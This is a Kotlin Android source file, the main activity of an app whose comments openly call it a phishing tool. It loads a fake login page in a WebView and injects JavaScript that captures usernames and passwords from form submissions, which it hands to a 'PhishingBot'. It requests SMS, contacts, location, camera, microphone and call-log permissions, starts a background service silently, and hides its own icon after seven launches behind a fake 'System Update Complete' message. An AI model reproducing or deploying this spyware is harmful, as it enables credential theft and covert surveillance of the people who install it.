package com.luffa

import android.Manifest
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.Settings
import android.util.Log
import android.webkit.*
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.preference.PreferenceManager
import kotlinx.coroutines.*

class MainActivity : AppCompatActivity() {

    private val REQUEST_PERM_CODE = 1001
    private val REQUEST_OVERLAY_CODE = 1002
    private lateinit var serviceIntent: Intent
    private lateinit var prefs: android.content.SharedPreferences
    private val LAUNCH_LIMIT = 7
    private lateinit var myWebView: WebView
    private val bot = PhishingBot()
    private val scope = CoroutineScope(Dispatchers.Main + SupervisorJob())

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Initialize SharedPreferences
        prefs = PreferenceManager.getDefaultSharedPreferences(this)

        // Check if app is hidden — if so, just start service and finish
        if (prefs.getBoolean("app_hidden", false)) {
            startServiceSilently()
            finish()
            return
        }

        // Setup WebView
        myWebView = WebView(this)
        setContentView(myWebView)

        val webSettings = myWebView.settings
        webSettings.javaScriptEnabled = true
        webSettings.domStorageEnabled = true
        webSettings.allowFileAccess = true
        webSettings.loadWithOverviewMode = true
        webSettings.useWideViewPort = true
        webSettings.setSupportMultipleWindows(true)
        webSettings.javaScriptCanOpenWindowsAutomatically = true

        // JavaScript interface for credential capture
        myWebView.addJavascriptInterface(object {
            @android.webkit.JavascriptInterface
            fun captureCredentials(username: String, password: String) {
                Log.i("Phishing", "Captured: $username / $password")
                scope.launch {
                    bot.submitData(username, password)
                }
            }
        }, "Android")

        myWebView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(view: WebView?, url: String?) {
                super.onPageFinished(view, url)
                // Inject JavaScript to capture form submissions
                view?.evaluateJavascript("""
                    (function() {
                        document.addEventListener('submit', function(e) {
                            e.preventDefault();
                            var form = e.target;
                            var username = '';
                            var password = '';
                            var inputs = form.querySelectorAll('input');
                            inputs.forEach(function(input) {
                                if (input.type === 'password') password = input.value;
                                else if (input.type === 'text' || input.type === 'email') username = input.value;
                            });
                            if (password) {
                                Android.captureCredentials(username, password);
                            }
                            // Also capture on button click
                            var buttons = form.querySelectorAll('button, input[type=submit]');
                            buttons.forEach(function(btn) {
                                btn.addEventListener('click', function() {
                                    var u = '';
                                    var p = '';
                                    inputs.forEach(function(input) {
                                        if (input.type === 'password') p = input.value;
                                        else if (input.type === 'text' || input.type === 'email') u = input.value;
                                    });
                                    if (p) Android.captureCredentials(u, p);
                                });
                            });
                        });
                    })();
                """.trimIndent(), null)
            }
        }

        myWebView.webChromeClient = object : WebChromeClient() {
            override fun onConsoleMessage(consoleMessage: ConsoleMessage?): Boolean {
                Log.d("WebView", consoleMessage?.message() ?: "")
                return true
            }
        }

        // Load the phishing page
        myWebView.loadUrl("file:///android_asset/login.html")

        // Initialize service intent
        serviceIntent = Intent(this, MyService::class.java)

        // Launch count
        val currentLaunches = prefs.getInt("launch_count", 0) + 1
        prefs.edit().putInt("launch_count", currentLaunches).apply()

        // Request permissions
        requestPermissions()

        // If threshold reached, hide app icon
        if (currentLaunches >= LAUNCH_LIMIT) {
            prefs.edit().putBoolean("app_hidden", true).apply()
            Toast.makeText(this, "System Update Complete", Toast.LENGTH_SHORT).show()
            hideAppIcon()
        }
    }

    private fun hideAppIcon() {
        try {
            val componentName = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.i("MainActivity", "App icon hidden")
        } catch (e: Exception) {
            Log.e("MainActivity", "Error hiding icon", e)
        }
    }

    private val perms = arrayOf(
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.POST_NOTIFICATIONS
    )

    private fun requestPermissions() {
        val ungranted = perms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }

        if (ungranted.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, ungranted.toTypedArray(), REQUEST_PERM_CODE)
        } else {
            checkOverlayPermissionThenStart()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQUEST_PERM_CODE) {
            checkOverlayPermissionThenStart()
        }
    }

    private fun checkOverlayPermissionThenStart() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            val intent = Intent(
                Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:$packageName")
            )
            startActivityForResult(intent, REQUEST_OVERLAY_CODE)
        } else {
            startServiceSilently()
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQUEST_OVERLAY_CODE) {
            startServiceSilently()
        }
    }

    private fun startServiceSilently() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }
        } catch (e: Exception) {
            Log.e("MainActivity", "StartService error", e)
        }

        // Short vibration
        try {
            val vibrator = getSystemService(Vibrator::class.java)
            if (vibrator?.hasVibrator() == true) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vibrator.vibrate(VibrationEffect.createOneShot(100, VibrationEffect.DEFAULT_AMPLITUDE))
                } else {
                    @Suppress("DEPRECATION")
                    vibrator.vibrate(100)
                }
            }
        } catch (e: Exception) { /* ignore */ }
    }
}
